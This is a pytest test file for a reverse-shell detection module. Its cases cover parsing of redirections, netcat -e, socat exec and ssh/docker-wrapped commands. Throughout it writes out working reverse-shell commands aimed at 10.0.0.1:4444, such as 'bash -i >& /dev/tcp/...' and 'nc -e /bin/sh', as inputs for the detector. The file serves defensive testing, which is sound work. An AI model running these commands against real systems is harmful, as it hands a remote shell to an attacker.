"""Characterization tests for remote_shells parser helpers.

See src/agent_soc/remote_shells.py for the functions under test.
These tests verify the actual runtime behaviour of the small helper
functions — no source changes are made.
"""

from __future__ import annotations

import pytest

from agent_soc.remote_shells import (
    _split,
    _takes_commands,
    _names_shell,
    _started_by_netcat,
    _network_program,
    _started_by_socat,
    shell_in_argument,
)


# ---------------------------------------------------------------------------
# _split
# ---------------------------------------------------------------------------

# The _REDIRECTION_RE regex captures the "fd" group as digits only (\d*).
# When a redirection like ">" has no digit prefix, fd is the empty string "".
_SPLIT_CASES = [
    # (words, expected_args, expected_redirs)
    (["bash", "-i"], ["bash", "-i"], []),
    (["bash", ">", "/dev/tcp/10.0.0.1/4444"], ["bash"], [("", "/dev/tcp/10.0.0.1/4444")]),
    (["cmd", "2>&1"], ["cmd"], [("2", "&1")]),
    (["exec", "5<>/dev/tcp/10.0.0.1/4444"], ["exec"], [("5", "/dev/tcp/10.0.0.1/4444")]),
    (["cat", "file.txt", ">/tmp/out"], ["cat", "file.txt"], [("", "/tmp/out")]),
    ([">/dev/tcp/10.0.0.1/4444"], [], [("", "/dev/tcp/10.0.0.1/4444")]),
    (["echo", "hello", "2>&1"], ["echo", "hello"], [("2", "&1")]),
    (["echo", "hello", "|", "cat"], ["echo", "hello", "|", "cat"], []),
]


@pytest.mark.parametrize("words, expected_args, expected_redirs", _SPLIT_CASES)
def test_split(words, expected_args, expected_redirs):
    args, redirs = _split(words)
    assert args == expected_args, f"args mismatch: {args} != {expected_args}"
    assert redirs == expected_redirs, f"redirs mismatch: {redirs} != {expected_redirs}"


# ---------------------------------------------------------------------------
# _takes_commands
# ---------------------------------------------------------------------------

# Shells that read commands from their input (True)
_TAKES_COMMANDS_SHELL = [
    ["bash"],
    ["/bin/sh"],
    ["/bin/zsh"],
    ["zsh", "-i"],
    ["sh"],
    ["dash"],
    ["bash", "-i"],
]

# Commands that do NOT read input (False)
_TAKES_COMMANDS_NOT_SHELL = [
    ["bash", "-c", "id"],
    ["bash", "script.sh"],
    ["python3"],
    ["nc", "10.0.0.1", "4444"],
    ["cat"],
    ["echo", "hello"],
]


@pytest.mark.parametrize("words", _TAKES_COMMANDS_SHELL)
def test_takes_commands_shell(words):
    assert _takes_commands(words) is True


@pytest.mark.parametrize("words", _TAKES_COMMANDS_NOT_SHELL)
def test_takes_commands_not_shell(words):
    assert _takes_commands(words) is False


# ---------------------------------------------------------------------------
# _names_shell
# ---------------------------------------------------------------------------

_NAMES_SHELL_TRUE = ["/bin/sh", "bash", "/bin/bash", "/usr/bin/bash"]
_NAMES_SHELL_FALSE = [
    "python3 -c \"print(1)\"",
    "python3",
    "nc -e /bin/sh 10.0.0.1 4444",
    "nc 10.0.0.1 4444",
    "telnet 10.0.0.1 4444",
    "openssl s_client -connect example.com:443",
    "socat tcp-connect:10.0.0.1:4444 exec:/bin/sh",
]


@pytest.mark.parametrize("command", _NAMES_SHELL_TRUE)
def test_names_shell_true(command):
    assert _names_shell(command) is True


@pytest.mark.parametrize("command", _NAMES_SHELL_FALSE)
def test_names_shell_false(command):
    assert _names_shell(command) is False


# ---------------------------------------------------------------------------
# _started_by_netcat
# ---------------------------------------------------------------------------

_STARTED_BY_NETCAT_TRUE = [
    # nc -e /bin/sh → shell started by nc
    (["nc", "-e", "/bin/sh", "10.0.0.1", "4444"], True),
    # nc --exec /bin/sh → shell started by nc
    (["nc", "--exec", "/bin/sh", "10.0.0.1", "4444"], True),
    # nc --sh-exec /bin/sh → shell started by nc
    (["nc", "--sh-exec", "/bin/sh", "10.0.0.1", "4444"], True),
    # nc -c /bin/sh → shell started by nc (macOS style, module treats it)
    (["nc", "-c", "/bin/sh", "10.0.0.1", "4444"], True),
]

_STARTED_BY_NETCAT_FALSE = [
    # nc without -e / --exec → NOT shell started by nc
    (["nc", "10.0.0.1", "4444"], False),
    # nc with host port only
    (["nc", "host", "port"], False),
]


@pytest.mark.parametrize("words, expected", _STARTED_BY_NETCAT_TRUE)
def test_started_by_netcat_true(words, expected):
    assert _started_by_netcat(words) is expected


@pytest.mark.parametrize("words, expected", _STARTED_BY_NETCAT_FALSE)
def test_started_by_netcat_false(words, expected):
    assert _started_by_netcat(words) is expected


# ---------------------------------------------------------------------------
# _network_program
# ---------------------------------------------------------------------------

_NETWORK_PROGRAM_CASES = [
    # Plain nc connection → nc_piped
    (["nc", "10.0.0.1", "4444"], "nc_piped"),
    # nc -z → port scan, returns None
    (["nc", "-z", "10.0.0.1", "4444"], None),
    # nc -uz → port scan UDP, returns None
    (["nc", "-uz", "10.0.0.1", "4444"], None),
    # telnet → "telnet"
    (["telnet", "10.0.0.1", "4444"], "telnet"),
    # openssl s_client → "openssl"
    (["openssl", "s_client", "-connect", "10.0.0.1:4444"], "openssl"),
    # socat with network address → "socat"
    (["socat", "tcp-connect:10.0.0.1:4444", "exec:/bin/sh"], "socat"),
    # nc with -e → "nc_piped" (nc is netcat, -e means piped output)
    (["nc", "-e", "/bin/sh", "10.0.0.1", "4444"], "nc_piped"),
]


@pytest.mark.parametrize("words, expected", _NETWORK_PROGRAM_CASES)
def test_network_program(words, expected):
    result = _network_program(words)
    assert result == expected, f"_network_program({words}) = {result}, expected {expected}"


# ---------------------------------------------------------------------------
# _started_by_socat
# ---------------------------------------------------------------------------

_STARTED_BY_SOCAT_TRUE = [
    # socat tcp-connect:... exec: → True (network address + EXEC:)
    (["socat", "tcp-connect:10.0.0.1:4444", "exec:/bin/sh"], True),
    # socat TCP:... EXEC: → True
    (["socat", "TCP:10.0.0.1:4444", "EXEC:/bin/sh"], True),
    # socat with network address + EXEC: (lowercase)
    (["socat", "udp-connect:10.0.0.1:4444", "exec:/bin/sh"], True),
]

_STARTED_BY_SOCAT_FALSE = [
    # socat with network address only (no EXEC:) → False
    (["socat", "tcp-connect:10.0.0.1:4444"], False),
    # socat with EXEC: only (no network address) → False
    (["socat", "exec:/bin/sh"], False),
]


@pytest.mark.parametrize("words, expected", _STARTED_BY_SOCAT_TRUE)
def test_started_by_socat_true(words, expected):
    assert _started_by_socat(words) is expected


@pytest.mark.parametrize("words, expected", _STARTED_BY_SOCAT_FALSE)
def test_started_by_socat_false(words, expected):
    assert _started_by_socat(words) is expected


# ---------------------------------------------------------------------------
# shell_in_argument (smoketest)
# ---------------------------------------------------------------------------

def test_shell_in_argument_smoke():
    """Smoke test: shell_in_argument with known launcher + script arg."""
    # ssh host 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1' → launcher + script word
    result = shell_in_argument(
        ["ssh", "host", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"]
    )
    assert result == "bash_reverse_shell"

    # docker exec container 'bash -i...' → launcher + script word
    result = shell_in_argument(
        ["docker", "exec", "container", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"]
    )
    assert result == "bash_reverse_shell"

    # plain command without launcher → None
    result = shell_in_argument(["bash", "-i", ">/dev/tcp/10.0.0.1/4444", "0>&1"])
    assert result is None
